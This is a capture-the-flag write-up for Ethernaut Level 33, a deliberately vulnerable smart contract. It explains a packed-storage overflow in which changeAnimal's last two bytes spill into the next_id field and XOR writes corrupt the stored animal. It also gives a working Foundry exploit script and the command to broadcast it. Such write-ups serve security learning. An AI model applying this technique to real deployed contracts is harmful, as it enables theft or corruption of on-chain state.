# Ethernaut — Level 33: Magic Animal Carousel

## The Challenge

The carousel has one magic rule: if you call `setAnimalAndSpin(animal)`, then `carousel[currentCrateId]` must contain exactly that animal afterward.

**Goal:** break this rule.

---

## Contract Overview

Each slot in the `carousel` mapping stores three fields packed into a single `uint256`:

```
bit: 255                176 175        160 159                  0
     [   animal (80bit)  ][  next_id(16) ][    owner (160bit)    ]
```

```solidity
uint256 constant ANIMAL_MASK   = uint256(type(uint80).max)  << 160 + 16; // << 176
uint256 constant NEXT_ID_MASK  = uint256(type(uint16).max)  << 160;
uint256 constant OWNER_MASK    = uint256(type(uint160).max);
```

### Key functions

**`encodeAnimalName(string)`** — encodes a string (max 12 bytes) into `uint256`:
```solidity
return uint256(bytes32(abi.encodePacked(animalName)) >> 160);
// string ends up in bits 95..0
```

**`setAnimalAndSpin(string)`** — writes animal to the *next* crate and advances `currentCrateId`:
```solidity
uint256 encodedAnimal = encodeAnimalName(animal) >> 16; // extra >> 16 → fits 80 bits
carousel[nextCrateId] = (carousel[nextCrateId] & ~NEXT_ID_MASK)
    ^ (encodedAnimal << 176)                            // XOR into animal zone
    | ((nextCrateId + 1) % MAX_CAPACITY) << 160         // new next_id
    | uint160(msg.sender);
currentCrateId = nextCrateId;
```

**`changeAnimal(string, crateId)`** — overwrites animal in an existing crate:
```solidity
uint256 encodedAnimal = encodeAnimalName(animal);       // no extra >> 16
carousel[crateId] = (encodedAnimal << 160)              // << 160, not << 176
    | (carousel[crateId] & NEXT_ID_MASK)                // OR with existing next_id
    | uint160(msg.sender);
```

---

## The Vulnerability

### Two functions encode differently

| Function | Extra shift | Bits used | Shift into slot |
|---|---|---|---|
| `setAnimalAndSpin` | `>> 16` after encode | 80 bits | `<< 176` |
| `changeAnimal` | none | 96 bits | `<< 160` |

For a **12-byte string**, `encodeAnimalName` returns data in bits 95..0.

In `changeAnimal`, after `<< 160`:
- bits 95..16 → bits 255..176 (animal zone)
- bits 15..0  → bits 175..160 (**next_id zone**)

The **last 2 bytes** of the animal name overflow into `next_id`.

### XOR overwrites instead of replacing

`setAnimalAndSpin` uses XOR to write the animal:
```solidity
(carousel[nextCrateId] & ~NEXT_ID_MASK) ^ (encodedAnimal << 176)
```

If the slot already has an animal, the result is `old_animal XOR new_animal` — not `new_animal`. So if `next_id` points back to the same crate, the validator's `setAnimalAndSpin("Goat")` will XOR "Goat" on top of whatever is already there, producing something that is **not "Goat"**.

---

## The Exploit

### Setup (fresh instance state)

On a fresh instance, the constructor sets:
```solidity
carousel[0] ^= 1 << 160; // next_id of crate 0 = 1
```

So `currentCrateId = 0` and crate 0 points to crate 1.

When the validator calls `setAnimalAndSpin("Goat")`:
1. reads `next_id` from crate 0 → `1`
2. writes "Goat" into crate 1 via XOR
3. sets `currentCrateId = 1`
4. reads `carousel[1] >> 176` and compares with "Goat"

### Attack

Call `changeAnimal` with a 12-byte animal name where the **last 2 bytes = `0x0001`**, targeting crate 1:

```
bytes: [G][o][a][t][G][o][a][t][G][o][0x00][0x01]
        ←——————— 10 bytes —————————→  ←— next_id=1 —→
```

After `changeAnimal(animal, 1)`:
- crate 1 contains "GoatGoatGo..." in the animal zone
- `next_id` of crate 1 = `1` (points to itself)

Now when the validator calls `setAnimalAndSpin("Goat")`:
- reads `next_id` from crate 0 → `1`
- writes into crate 1: `"GoatGoatGo..." XOR "Goat"` → **not "Goat"**
- validator reads `carousel[1] >> 176` → ≠ "Goat" → **level passed** ✓

---

## Solution Script

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import "forge-std/Script.sol";

interface IMagicAnimalCarousel {
    function currentCrateId() external view returns (uint256);
    function carousel(uint256 crateId) external view returns (uint256);
    function changeAnimal(string calldata animal, uint256 crateId) external;
}

contract SolveCarousel is Script {
    function run() external {
        address instance = vm.envAddress("LEVEL");
        IMagicAnimalCarousel carousel = IMagicAnimalCarousel(instance);

        // Last 2 bytes = 0x0001 → overflows into next_id, making crate 1 point to itself
        bytes10 prefix = bytes10("GoatGoatGo");
        bytes2 selfRef = bytes2(uint16(1));
        string memory animal = string(abi.encodePacked(prefix, selfRef));

        vm.startBroadcast();
        carousel.changeAnimal(animal, 1);
        vm.stopBroadcast();

        uint256 slot = carousel.carousel(1);
        console.log("next_id of crate 1:", (slot >> 160) & 0xFFFF); // should be 1
    }
}
```

### Run

```bash
LEVEL=<your_instance_address> \
forge script script/SolveCarousel.s.sol \
  --rpc-url $RPC_URL \
  --account <your_account> \
  --broadcast
```

Then submit the instance in the Ethernaut UI.

---

## Key Takeaways

- **Bit packing** is a common gas optimization in Solidity — always check that field boundaries are correctly enforced.
- **Inconsistent encoding** between two functions that handle the same data is a red flag.
- **XOR-based writes** do not overwrite — they combine with existing data, which can be exploited if an attacker controls what's already in the slot.
- Even a **2-byte overflow** into an adjacent packed field can corrupt protocol logic.